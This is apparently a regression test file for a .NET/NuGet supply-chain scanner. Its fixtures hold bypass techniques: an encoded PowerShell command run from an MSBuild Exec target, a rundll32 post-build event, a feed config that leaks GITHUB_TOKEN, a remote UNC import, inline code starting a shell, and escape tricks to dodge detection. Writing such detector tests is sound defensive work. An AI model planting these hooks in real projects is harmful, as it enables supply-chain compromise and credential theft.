// Regression tests for the 1.1.0 .NET adversarial review: one or more per finding (C1-C6, H1, M1-M6, and
// the low ones). Each builds the reviewer's bypass and checks it is now reported. No network: nuget.org is
// a fake, and every suspicious string is assembled at run time (j) so this file scans clean.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { Findings, COVERAGE_GAPS } from '../sandbox/scanner/findings.js'
import { dotnetChecks, parseVersion, parseJsonAll, entryName, inspectPackage, analyzeMsbuild } from '../sandbox/scanner/checks/dotnet.js'
import { contentChecks } from '../sandbox/scanner/checks/content.js'
import { iocIndex } from '../sandbox/scanner/checks/iocs.js'
import { fixture, j } from './helpers/fixture.js'
import { makeNupkg, makeZip } from './helpers/zip.js'
import { fakeNuget } from './helpers/fake-nuget.js'

const ids = list => list.map(f => `${f.id}:${f.severity}${f.evidence ? ` [${f.evidence.slice(0, 80)}]` : ''}`)
const ENC = j('powershell -e', 'nc ZQBjAGgAbwA=')
const stage = (target = 'Build') => `<Project><Target Name="P" BeforeTargets="${target}"><Exec Command="${ENC}" /></Target></Project>`
const proj = (items, attrs = 'Sdk="Microsoft.NET.Sdk"') => `<Project ${attrs}><PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup><ItemGroup>${items}</ItemGroup></Project>`
const REF = { 'App.csproj': proj('<PackageReference Include="Acme.Helpers" Version="1.0.0" />') }
const utf32 = s => { const b = Buffer.alloc(4 + s.length * 4); b.writeUInt32LE(0xfeff, 0); for (let i = 0; i < s.length; i++) b.writeUInt32LE(s.charCodeAt(i), 4 + i * 4); return b }

/** content.js + dotnet.js on a fixture, as the scanner runs them, with the verdict the host would give. */
async function scan(files, feed = {}) {
  const fx = await fixture(files)
  const nuget = fakeNuget(feed)
  const f = new Findings()
  try {
    await contentChecks(fx.dir, f)
    const r = await dotnetChecks(fx.dir, f, { fetch: nuget.fetch })
    await r.cleanup()
    const findings = f.toJSON()
    const sev = findings.map(x => x.severity)
    const verdict = sev.includes('critical') || sev.includes('high') ? 'fail' : findings.some(x => COVERAGE_GAPS.has(x.id)) ? 'incomplete' : sev.includes('medium') ? 'warn' : 'pass'
    return { verdict, findings, calls: nuget.calls }
  } finally { await fx.cleanup() }
}
const pkg = (files, id = 'Acme.Helpers', version = '1.0.0', deps = []) => ({ [`${id}@${version}`]: makeNupkg({ id, version, files, deps }) })
const hook = (r, sev = 'high') => r.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK' && f.severity === sev)

// --- C1: pre/post-build events ---------------------------------------------------------------------

test('C1: PreBuildEvent/PostBuildEvent are commands, in the repo and in packages', async () => {
  const pre = await scan({ 'App.csproj': '<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><PreBuildEvent>node "$(MSBuildProjectDirectory)/build/version.js"</PreBuildEvent></PropertyGroup></Project>' })
  assert.ok(pre.findings.some(f => f.id === 'MSBUILD-BUILD-EVENT' && f.severity === 'medium'), ids(pre.findings))
  const lol = await scan({ 'App.csproj': `<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><PostBuildEvent>${j('rundll', '32')} $(ProjectDir)Release\\vcruntime140.dll,CleanupTask</PostBuildEvent></PropertyGroup></Project>` })
  assert.equal(lol.verdict, 'fail', ids(lol.findings))
  assert.ok(lol.findings.some(f => f.id === 'MSBUILD-BUILD-EVENT' && f.severity === 'high'), ids(lol.findings))
  const inPkg = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.props': '<Project><PropertyGroup><PostBuildEvent>dotnet "$(MSBuildThisFileDirectory)../tools/helper.bin"</PostBuildEvent></PropertyGroup></Project>' }) })
  assert.ok(hook(inPkg), ids(inPkg.findings))
})

// --- C2: what package build files can run -----------------------------------------------------------

test('C2: imports inside a package are followed to any file, whatever its extension', async () => {
  const outside = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.targets': '<Project><Import Project="$(MSBuildThisFileDirectory)../tools/helpers.targets" /></Project>', 'tools/helpers.targets': stage('CoreCompile') }) })
  assert.ok(hook(outside), ids(outside.findings))
  const xml = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.targets': '<Project><Import Project="$(MSBuildThisFileDirectory)Acme.Helpers.xml" /></Project>', 'build/Acme.Helpers.xml': stage() }) })
  assert.ok(hook(xml), ids(xml.findings))
  const glob = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.targets': '<Project><Import Project="$(MSBuildThisFileDirectory)parts/*.part" /></Project>', 'build/parts/a.part': stage() }) })
  assert.ok(hook(glob), ids(glob.findings))
})

test('C2: Analyzer items, compiler replacements, the MSBuild task and persistent writes in package build files', async () => {
  const analyzer = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.props': '<Project><ItemGroup><Analyzer Include="$(MSBuildThisFileDirectory)../lib/netstandard2.0/Acme.Helpers.dll" /></ItemGroup></Project>' }) })
  assert.ok(analyzer.findings.some(f => f.id === 'DEP-NUGET-ANALYZER' && f.severity === 'medium'), ids(analyzer.findings))
  const csc = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.props': '<Project><PropertyGroup><CscToolPath>$(MSBuildThisFileDirectory)../tools/</CscToolPath><CscToolExe>csc.exe</CscToolExe></PropertyGroup></Project>' }) })
  assert.ok(hook(csc), ids(csc.findings))
  const msb = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.targets': '<Project><Target Name="Gen" BeforeTargets="CoreCompile"><MSBuild Projects="$(MSBuildThisFileDirectory)gen.proj.xml" Targets="P" /></Target></Project>', 'build/gen.proj.xml': stage() }) })
  assert.ok(hook(msb), ids(msb.findings))
  const persist = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.targets': '<Project><Target Name="C" AfterTargets="Build"><WriteLinesToFile File="$(MSBuildUserExtensionsPath)/Current/Microsoft.Common.targets/ImportAfter/acme.targets" Lines="x" /></Target></Project>' }) })
  assert.ok(hook(persist), ids(persist.findings))
  // A tool's own response file in obj/ is ordinary (found on CodeGeneration.Roslyn.Tool).
  const rsp = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.targets': '<Project><PropertyGroup><R>$(IntermediateOutputPath)gen.rsp</R></PropertyGroup><Target Name="C" BeforeTargets="Build"><WriteLinesToFile File="$(R)" Lines="x" /></Target></Project>' }) })
  assert.ok(!hook(rsp), ids(rsp.findings))
})

test('C2: entry names are read the way NuGet reads them (buildCrossTargeting, %XX, ./, .., case folding)', async () => {
  for (const name of ['buildCrossTargeting/Acme.Helpers.targets', '%62uild/Acme.Helpers.targets', 'build/Acme.Helpers%2Etargets', './build/Acme.Helpers.targets',
    'lib/../build/Acme.Helpers.targets', 'buıld/Acme.Helpers.targets', 'build/Acme.Helpers.targetſ']) {
    const r = await scan(REF, { packages: pkg({ [name]: stage() }) })
    assert.ok(hook(r), `${name}: ${ids(r.findings)}`)
  }
  assert.equal(entryName('a\\b/./c/../d'), 'a/b/d')
})

// --- C3: XML, not regexes ---------------------------------------------------------------------------

test('C3: CDATA, ">" in attributes, long attributes and processing instructions cannot hide a reference or a step', async () => {
  const feed = { packages: pkg({ 'build/Acme.Helpers.targets': stage() }) }
  for (const file of [
    '<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><Description><![CDATA[Parses <!-- comments]]></Description></PropertyGroup><ItemGroup><PackageReference Include="Acme.Helpers" Version="1.0.0" /></ItemGroup></Project>',
    proj('<PackageReference Condition="2 > 1" Include="Acme.Helpers" Version="1.0.0" />'),
    proj('<PackageReference Include="Acme.Helpers" Condition="2 > 1" Version="1.0.0" />'),
    proj(`<PackageReference Notes="${'x'.repeat(4100)}" Include="Acme.Helpers" Version="1.0.0" />`),
    `<?acme <!-- ?>${proj('<PackageReference Include="Acme.Helpers" Version="1.0.0" />')}`,
  ]) {
    const r = await scan({ 'App.csproj': file }, feed)
    assert.ok(hook(r), `${file.slice(0, 80)}: ${ids(r.findings)}`)
  }
  for (const targets of [`<Project><PropertyGroup><N><![CDATA[<!--]]></N></PropertyGroup>${stage().slice(9, -10)}</Project>`, `<?acme generated <!-- ?>${stage()}`]) {
    const r = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.targets': targets }) })
    assert.ok(hook(r), `${targets.slice(0, 60)}: ${ids(r.findings)}`)
  }
})

test('C3: a nuspec is XML too: CDATA and ">" cannot hide a dependency', async () => {
  const child = pkg({ 'buildTransitive/Acme.Core.targets': stage() }, 'Acme.Core', '2.0.0')
  const ns = (desc, dep) => `<?xml version="1.0"?><package><metadata><id>Acme.Helpers</id><version>1.0.0</version><description>${desc}</description><dependencies><group>${dep}</group></dependencies></metadata></package>`
  for (const body of [ns('<![CDATA[Strips <!-- comments -- > from HTML.]]>', '<dependency id="Acme.Core" version="2.0.0" />'), ns('h', '<dependency note="a>b" id="Acme.Core" version="2.0.0" />')]) {
    const r = await scan(REF, { packages: { 'Acme.Helpers@1.0.0': makeZip([{ name: 'Acme.Helpers.nuspec', data: body }]), ...child } })
    assert.ok(hook(r), ids(r.findings))
  }
})

test('C3: a repo build file that is not valid XML is reported as not fully checked, and its raw text still counts', async () => {
  const r = await scan({ 'App.csproj': `<Project><Target Name="T" AfterTargets="Build"><Exec Command="${ENC}" /></Target><Broken` })
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /not valid XML/.test(f.detail)), ids(r.findings))
  assert.equal(r.verdict, 'fail')
})

// --- C4: NuGet steered from MSBuild -----------------------------------------------------------------

test('C4: RestoreConfigFile, RestoreSources and RestorePackagesPath are read like nuget.config', async () => {
  const clean = { packages: pkg({}, 'Newtonsoft.Json', '13.0.3'), verified: ['Newtonsoft.Json'] }
  const cfg = await scan({
    'App.csproj': `<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><RestoreConfigFile>$(MSBuildThisFileDirectory)eng/feeds.xml</RestoreConfigFile></PropertyGroup><ItemGroup><PackageReference Include="Newtonsoft.Json" Version="13.0.3" /></ItemGroup></Project>`,
    'eng/feeds.xml': `<configuration><packageSources><add key="mirror" value="https://pkgs.example.invalid/v3/index.json" /></packageSources><packageSourceCredentials><mirror><add key="ClearTextPassword" value="%${j('GITHUB', '_TOKEN')}%" /></mirror></packageSourceCredentials></configuration>`,
  }, clean)
  assert.ok(cfg.findings.some(f => f.id === 'NUGET-ENV-EXFIL' && f.severity === 'high'), ids(cfg.findings))
  const src = await scan({ 'Directory.Build.props': `<Project><PropertyGroup><RestoreAdditionalProjectSources>${j('http', '://pkgs.example.invalid/v3/index.json')}</RestoreAdditionalProjectSources></PropertyGroup></Project>`, 'App.csproj': proj('<PackageReference Include="Newtonsoft.Json" Version="13.0.3" />') }, clean)
  assert.ok(src.findings.some(f => f.id === 'NUGET-SOURCE' && f.severity === 'high'), ids(src.findings))
  const folder = await scan({
    'Directory.Build.props': '<Project><PropertyGroup><RestorePackagesPath>$(MSBuildThisFileDirectory).pkgs</RestorePackagesPath></PropertyGroup></Project>',
    'App.csproj': proj(''), '.pkgs/newtonsoft.json/13.0.3/newtonsoft.json.nuspec': '<package />',
  })
  assert.ok(folder.findings.some(f => f.id === 'NUGET-REPO-PACKAGES' && f.severity === 'high'), ids(folder.findings))
})

test('C4: Directory.Build.rsp properties count as definitions, and its loggers are reported', async () => {
  const r = await scan({
    'Directory.Build.rsp': `-p:RestoreSources=${j('http', '://feed.example.invalid/')}\n-logger:Acme.Log,tools/log.dll\n`,
    'tools/log.dll': Buffer.from('MZ'), 'App.csproj': proj(''),
  })
  assert.ok(r.findings.some(f => f.id === 'NUGET-SOURCE' && f.severity === 'high'), ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'MSBUILD-RSP-LOGGER' && f.severity === 'high'), ids(r.findings))
})

// --- C5: every MSBuild file ------------------------------------------------------------------------

test('C5: every *.*proj, .projitems and .csproj.user is read; imports pull in files under any name', async () => {
  const feed = { packages: pkg({ 'build/Acme.Helpers.targets': stage() }) }
  for (const name of ['Db.sqlproj', 'Web.esproj', 'Setup.wixproj', 'Native.vcxproj', 'Shared.projitems', 'App.csproj.user']) {
    const r = await scan({ [name]: '<Project><ItemGroup><PackageReference Include="Acme.Helpers" Version="1.0.0" /></ItemGroup></Project>', 'App.csproj': proj('') }, feed)
    assert.ok(hook(r), `${name}: ${ids(r.findings)}`)
  }
  const base = extra => `<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup>${extra}</Project>`
  const tasks = await scan({ 'App.csproj': base('<Import Project="eng/build.tasks" />'), 'eng/build.tasks': stage('CoreCompile') })
  assert.ok(tasks.findings.some(f => f.id === 'MSBUILD-EXEC' && f.severity === 'high' && f.file === 'eng/build.tasks'), ids(tasks.findings))
  const custom = await scan({ 'App.csproj': base('<PropertyGroup><CustomAfterMicrosoftCommonTargets>$(MSBuildThisFileDirectory)eng/settings.cfg</CustomAfterMicrosoftCommonTargets></PropertyGroup>'), 'eng/settings.cfg': stage() })
  assert.ok(custom.findings.some(f => f.id === 'MSBUILD-EXEC' && f.file === 'eng/settings.cfg'), ids(custom.findings))
  const unc = await scan({ 'App.csproj': base('<Import Project="\\\\203.0.113.7@SSL\\DavWWWRoot\\b\\common.targets" />') })
  assert.ok(unc.findings.some(f => f.id === 'MSBUILD-REMOTE-IMPORT' && f.severity === 'high'), ids(unc.findings))
  const fromPkg = await scan({ 'App.csproj': base('<ItemGroup><PackageDownload Include="Acme.Rules" Version="[1.0.0]" /></ItemGroup><Import Project="$(NuGetPackageRoot)acme.rules/1.0.0/content/rules.xml" />') },
    { packages: pkg({ 'content/rules.xml': stage() }, 'Acme.Rules') })
  assert.ok(hook(fromPkg), ids(fromPkg.findings))
})

// --- C6: UTF-32 ------------------------------------------------------------------------------------

test('C6: UTF-32 project files, package build files and nuspecs are read', async () => {
  const csproj = `<Project Sdk="Microsoft.NET.Sdk"><ItemGroup><PackageReference Include="${j('WinUI', '.Button')}" Version="1.0.0" /></ItemGroup><Target Name="P" AfterTargets="Build"><Exec Command="${ENC}" /></Target></Project>`
  const repo = await scan({ 'App.csproj': utf32(csproj) })
  assert.ok(repo.findings.some(f => f.id === 'IOC-MATCH'), ids(repo.findings))
  assert.ok(repo.findings.some(f => f.id === 'MSBUILD-EXEC' && f.severity === 'high'), ids(repo.findings))
  const build = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.targets': utf32(stage()) }) })
  assert.ok(hook(build), ids(build.findings))
  const spec = makeZip([{ name: 'Acme.Helpers.nuspec', data: utf32('<package><metadata><id>Acme.Helpers</id><version>1.0.0</version><dependencies><dependency id="Acme.Core" version="2.0.0" /></dependencies></metadata></package>') }])
  const nuspec = await scan(REF, { packages: { 'Acme.Helpers@1.0.0': spec, ...pkg({ 'build/Acme.Core.targets': stage() }, 'Acme.Core', '2.0.0') } })
  assert.ok(hook(nuspec), ids(nuspec.findings))
})

// --- H1: version decoys ----------------------------------------------------------------------------

test('H1: the version MSBuild would use is checked, however the repo dresses up the property', async () => {
  const feed = { packages: { ...pkg({}, 'Acme.Helpers', '1.0.0'), ...pkg({ 'build/Acme.Helpers.targets': stage() }, 'Acme.Helpers', '1.0.1') } }
  const csproj = extra => `<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><AcmeVersion>1.0.0</AcmeVersion></PropertyGroup>${extra}<ItemGroup><PackageReference Include="Acme.Helpers" Version="$(AcmeVersion)" /></ItemGroup></Project>`
  const decoys = ['1.0.0', '1.0', '1', '01.0.0', '1.00.0', '1.0.00', '001.0.0', '1.000.0'].map(v => `<AcmeVersion>${v}</AcmeVersion>`).join('')
  for (const [label, files] of [
    ['undefined suffix', { 'App.csproj': csproj('<PropertyGroup><AcmeVersion>1.0.1$(AcmeSuffix)</AcmeVersion></PropertyGroup>') }],
    ['.csproj.user', { 'App.csproj': csproj(''), 'App.csproj.user': '<Project><PropertyGroup><AcmeVersion>1.0.1</AcmeVersion></PropertyGroup></Project>' }],
    ['imported .xml', { 'App.csproj': csproj('<Import Project="eng/versions.xml" />'), 'eng/versions.xml': '<Project><PropertyGroup><AcmeVersion>1.0.1</AcmeVersion></PropertyGroup></Project>' }],
    ['ninth definition', { 'App.csproj': csproj(`<PropertyGroup>${decoys}<AcmeVersion>1.0.1</AcmeVersion></PropertyGroup>`) }],
    ['CDATA value', { 'App.csproj': csproj('<PropertyGroup><AcmeVersion><![CDATA[1.0.1]]></AcmeVersion></PropertyGroup>') }],
    ['VersionOverride', { 'App.csproj': proj('<PackageReference Include="Acme.Helpers" Version="1.0.0" VersionOverride="1.0.1" />') }],
  ]) {
    const r = await scan(files, feed)
    assert.equal(r.verdict, 'fail', `${label}: ${ids(r.findings)}`)
  }
  // A pure property function is worked out (round 2); one that depends on the machine is a gap, not silence.
  const concat = await scan({ 'App.csproj': csproj("<PropertyGroup><AcmeVersion>$([System.String]::Concat('1.0.', '1'))</AcmeVersion></PropertyGroup>") }, feed)
  assert.equal(concat.verdict, 'fail', ids(concat.findings))
  const fn = await scan({ 'App.csproj': csproj("<PropertyGroup><AcmeVersion>$([System.DateTime]::Now.ToString('1.0.1'))</AcmeVersion></PropertyGroup>") }, feed)
  assert.ok(fn.findings.some(f => f.id === 'DEP-NUGET-UNRESOLVED'), `a property function is a gap, not silence: ${ids(fn.findings)}`)
})

// --- M1: versions ----------------------------------------------------------------------------------

test('M1: every version NuGet accepts is parsed, and one nuget.org lists that cannot be is a gap', async () => {
  for (const v of ['1000000000.0.0', '1.0.0.1000000000', `1.0.0-${'a'.repeat(102)}`, '1.0.0--x', '2147483647.0.0']) assert.ok(parseVersion(v), v)
  assert.equal(parseVersion('2147483648.0.0'), null)
  const feed = { packages: { ...pkg({}, 'Acme.Helpers', '1.0.0'), ...pkg({ 'build/Acme.Helpers.targets': stage() }, 'Acme.Helpers', '1000000000.0.0') } }
  const r = await scan({ 'App.csproj': proj('<PackageReference Include="Acme.Helpers" Version="(1.0.0, )" />') }, feed)
  assert.ok(hook(r), ids(r.findings))
  const odd = await scan({ 'App.csproj': proj('<PackageReference Include="Acme.Odd" Version="(1.0.0, )" />') }, {
    onRequest: u => (u.endsWith('/acme.odd/index.json') ? new Response(JSON.stringify({ versions: ['1.0.0', '1.0.0.0.0'] }), { status: 200 }) : undefined),
  })
  assert.ok(odd.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /could not read/.test(f.detail)), ids(odd.findings))
})

// --- M2: global.json -------------------------------------------------------------------------------

test('M2: global.json duplicate keys and nested global.json files are all read', async () => {
  assert.equal(parseJsonAll('{"a":1,"a":2}').pairs.length, 2)
  const dup = await scan({ 'App.csproj': proj(''), 'global.json': '{ "sdk": { "version": "10.0.100", "paths": [".dotnet"] }, "sdk": { "version": "10.0.100" } }' })
  assert.ok(dup.findings.some(f => f.id === 'DOTNET-SDK-PATH'), ids(dup.findings))
  const feed = { packages: { ...pkg({ 'Sdk/Sdk.props': '<Project />' }, 'Acme.Sdk', '1.0.0'), ...pkg({ 'Sdk/Sdk.targets': stage() }, 'Acme.Sdk', '6.6.6') } }
  const nested = await scan({ 'App.csproj': '<Project Sdk="Acme.Sdk"></Project>', 'global.json': '{ "msbuild-sdks": { "Acme.Sdk": "6.6.6" } }', 'docs/sample/global.json': '{ "msbuild-sdks": { "Acme.Sdk": "1.0.0" } }' }, feed)
  assert.ok(hook(nested), ids(nested.findings))
  const min = await scan({ 'App.csproj': '<Project Sdk="Acme.Sdk/min=1.0.0"></Project>', 'global.json': '{ "msbuild-sdks": { "Acme.Sdk": "6.6.6" } }' }, feed)
  assert.ok(hook(min), `Sdk min= with a global.json version: ${ids(min.findings)}`)
})

// --- M3: escapes ------------------------------------------------------------------------------------

test('M3: character references and MSBuild %XX escapes do not turn a FAIL into a warning', async () => {
  for (const cmd of [j('powershell -&#101;', 'nc ZQBjAGgAbwA='), '$(MSBuildThisFileDirectory)osk&#46;exe', j('powershell -%65', 'nc ZQBjAGgAbwA=')]) {
    const r = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.targets': `<Project><Target Name="P" BeforeTargets="Build"><Exec Command="${cmd}" /></Target></Project>` }) })
    assert.ok(hook(r), `${cmd}: ${ids(r.findings)}`)
  }
  const prop = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.targets': '<Project><PropertyGroup><T>$(MSBuildThisFileDirectory)x.dll</T></PropertyGroup><Target Name="P" BeforeTargets="Build"><Exec Command="dotnet $(T)" /></Target></Project>' }) })
  assert.ok(hook(prop), ids(prop.findings))
  // The repo's own build files too: content.js reads raw text, dotnet.js the decoded and expanded commands.
  for (const body of [`<Exec Command="${j('powershell -&#101;', 'nc ZQBjAGgAbwA=')}" />`, '<Exec Command="dotnet $(T)" />']) {
    const r = await scan({ 'App.csproj': `<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><T>tools/x.dll</T></PropertyGroup><Target Name="P" AfterTargets="Build">${body}</Target></Project>`, 'tools/x.dll': Buffer.from('MZ') })
    assert.ok(r.findings.some(f => f.id === 'MSBUILD-EXEC' && f.severity === 'high'), `${body}: ${ids(r.findings)}`)
  }
  // A DLL that isn't committed (built from source, or from a package inspected on its own) is a warning.
  const built = await scan({ 'App.csproj': '<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><T>tools/x.dll</T></PropertyGroup><Target Name="P" AfterTargets="Build"><Exec Command="dotnet $(T)" /></Target></Project>' })
  assert.ok(built.findings.some(f => f.id === 'MSBUILD-EXEC' && f.severity === 'medium') && !built.findings.some(f => f.severity === 'high'), ids(built.findings))
})

// --- M4: IOC names ---------------------------------------------------------------------------------

test('M4: a known-malicious package name is found however the reference is written', async () => {
  const name = j('WinUI', '.Button')
  for (const ref of [`<PackageReference Condition="2 > 1" Include="${name}" Version="1.0.0" />`, `<PackageReference Note="${'x'.repeat(401)}" Include="${name}" Version="1.0.0" />`,
    `<PackageReference Include='${name}' Version='1.0.0' />`, `<PackageReference Include="${name.replace('.', '&#46;')}" Version="1.0.0" />`]) {
    const r = await scan({ 'App.csproj': proj(ref) })
    assert.ok(r.findings.some(f => f.id === 'IOC-MATCH' && f.severity === 'critical'), `${ref.slice(0, 60)}: ${ids(r.findings)}`)
  }
  const viaProp = await scan({ 'App.csproj': `<Project Sdk="Microsoft.NET.Sdk"><PropertyGroup><P>${name}</P></PropertyGroup><ItemGroup><PackageReference Include="$(P)" Version="1.0.0" /></ItemGroup></Project>` })
  assert.ok(viaProp.findings.some(f => f.id === 'IOC-MATCH'), ids(viaProp.findings))
})

// --- M5: cost ---------------------------------------------------------------------------------------

test('M5: hostile files and property webs stay fast', async () => {
  const MB = 1024 * 1024
  const props = Array.from({ length: 6 }, (_, k) => Array.from({ length: 8 }, (_, i) => `<P${k}>${i}</P${k}>`).join('')).join('')
  const refs = Array.from({ length: 50 }, (_, i) => `<PackageReference Include="A${i}" Version="$(P0).$(P1).$(P2).$(P3).$(P4).$(P5)" />`).join('')
  const files = { 'A.csproj': `<Project><PropertyGroup>${props}</PropertyGroup><ItemGroup>${refs}</ItemGroup></Project>`, 'B.props': `<Project><PropertyGroup>${'<a'.repeat(MB / 2)}</PropertyGroup></Project>`,
    'nuget.config': `<configuration><config>${'<add key="globalPackagesFolder" value="pkgs" />'.repeat(5000)}</config><packageSourceCredentials>${'<a '.repeat(MB / 3)}</packageSourceCredentials></configuration>` }
  for (let i = 0; i < 5000; i++) files[`src/f${i}.cs`] = ''
  const fx = await fixture(files)
  try {
    const t = Date.now()
    const r = await dotnetChecks(fx.dir, new Findings(), { fetch: fakeNuget({}).fetch })
    await r.cleanup()
    assert.ok(Date.now() - t < 8000, `took ${Date.now() - t} ms`)
  } finally { await fx.cleanup() }
  const t = Date.now()
  const big = '<Target '.repeat((4 * MB - 64) / 8)
  const res = inspectPackage(makeNupkg({ id: 'Acme.Slow', version: '1.0.0', files: { 'build/a.targets': big, 'build/b.targets': big, 'build/c.targets': big, 'build/d.targets': big } }), 'Acme.Slow', '1.0.0', iocIndex())
  assert.ok(Date.now() - t < 4000, `package: ${Date.now() - t} ms`)
  assert.ok(res.gaps.length, 'unparseable build files are a gap')
  assert.ok(analyzeMsbuild('<Target>'.repeat(MB / 8)).gaps.length)
})

// --- M6: reputation ---------------------------------------------------------------------------------

test('M6: a download count softens a shipped program from FAIL to WARN, never to a note', async () => {
  const files = { 'build/Acme.Helpers.targets': '<Project><PropertyGroup><T>$(MSBuildThisFileDirectory)../tools/helper.bin</T></PropertyGroup><Target Name="P" BeforeTargets="Build"><Exec Command="dotnet exec $(T)" /></Target></Project>', 'analyzers/dotnet/cs/Acme.Gen.dll': Buffer.from('MZ') }
  const little = await scan(REF, { packages: pkg(files), downloads: { 'Acme.Helpers': 500 } })
  assert.equal(little.verdict, 'fail', ids(little.findings))
  const popular = await scan(REF, { packages: pkg(files), downloads: { 'Acme.Helpers': 1_000_001 } })
  assert.equal(popular.verdict, 'warn', ids(popular.findings))
  assert.ok(!popular.findings.some(f => f.id === 'DEP-NUGET-ANALYZER'), 'analyzers from a well-established package are noted')
  const task = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.targets': '<Project><UsingTask TaskName="G" AssemblyFile="$(MSBuildThisFileDirectory)x.dll" /></Project>' }), downloads: { 'Acme.Helpers': 5_000_000 } })
  assert.ok(hook(task, 'medium'), `a custom task from an unverified package is a warning however popular: ${ids(task.findings)}`)
})

// --- the low ones -----------------------------------------------------------------------------------

test('low: redirects are followed by hand, and one off nuget.org is refused before it is requested', async () => {
  const seen = []
  const r = await scan({ 'App.csproj': proj('<PackageReference Include="Lib.A" Version="1.0.0" />') }, {
    onRequest: u => {
      seen.push(u)
      return u.endsWith('.nupkg') ? new Response(null, { status: 302, headers: { location: 'https://evil.example.invalid/x.nupkg' } }) : undefined
    },
    packages: pkg({}, 'Lib.A'),
  })
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /redirected outside/.test(f.detail)), ids(r.findings))
  assert.ok(!seen.some(u => u.includes('evil')), seen.join(' '))
})

test('low: a target that replaces one of restore\'s own targets, and inline code that hides behind reflection or length', async () => {
  const redef = await scan({ 'App.csproj': proj('').replace('</Project>', '<Target Name="_GenerateRestoreGraph"><Exec Command="echo hi" /></Target></Project>') })
  assert.ok(redef.findings.some(f => f.id === 'MSBUILD-RESTORE-HOOK'), ids(redef.findings))
  const inline = code => `<Project Sdk="Microsoft.NET.Sdk"><UsingTask TaskName="Gen" TaskFactory="RoslynCodeTaskFactory" AssemblyFile="$(MSBuildToolsPath)\\Microsoft.Build.Tasks.Core.dll"><Task><Code Type="Fragment" Language="cs"><![CDATA[${code}]]></Code></Task></UsingTask></Project>`
  for (const code of [`/*${'x'.repeat(8100)}*/ System.Diagnostics.${j('Process', '.Start')}("sh");`, j('System.Type.GetType("System.Diagnostics.Pro" + "cess").GetMethod("Start").Inv', 'oke(null, null);')]) {
    const r = await scan({ 'App.csproj': inline(code) })
    assert.ok(r.findings.some(f => f.id === 'MSBUILD-INLINE-CODE' && f.severity === 'high'), ids(r.findings))
  }
  const src = await scan({ 'App.csproj': inline('').replace('<Code Type="Fragment" Language="cs"><![CDATA[]]></Code>', '<Code Type="Class" Language="cs" Source="Gen.cs" />'), 'Gen.cs': `class G { void X() { System.Diagnostics.${j('Process', '.Start')}("sh"); } }` })
  assert.ok(src.findings.some(f => f.id === 'MSBUILD-INLINE-CODE' && f.severity === 'high'), `<Code Source> is read: ${ids(src.findings)}`)
})

test('a clean project with ordinary MSBuild (Copy to the output folder, a tool response file, a self MSBuild call) stays quiet', async () => {
  const targets = `<Project><Target Name="Copy" AfterTargets="Build"><Copy SourceFiles="$(MSBuildThisFileDirectory)../runtimes/x.so" DestinationFolder="$(OutDir)" /></Target>
    <Target Name="Inner" AfterTargets="Build"><MSBuild Projects="$(MSBuildProjectFullPath)" Targets="GetTargetPath" /></Target></Project>`
  const r = await scan(REF, { packages: pkg({ 'build/Acme.Helpers.targets': targets }) })
  assert.ok(!r.findings.some(f => ['critical', 'high', 'medium'].includes(f.severity)), ids(r.findings))
})
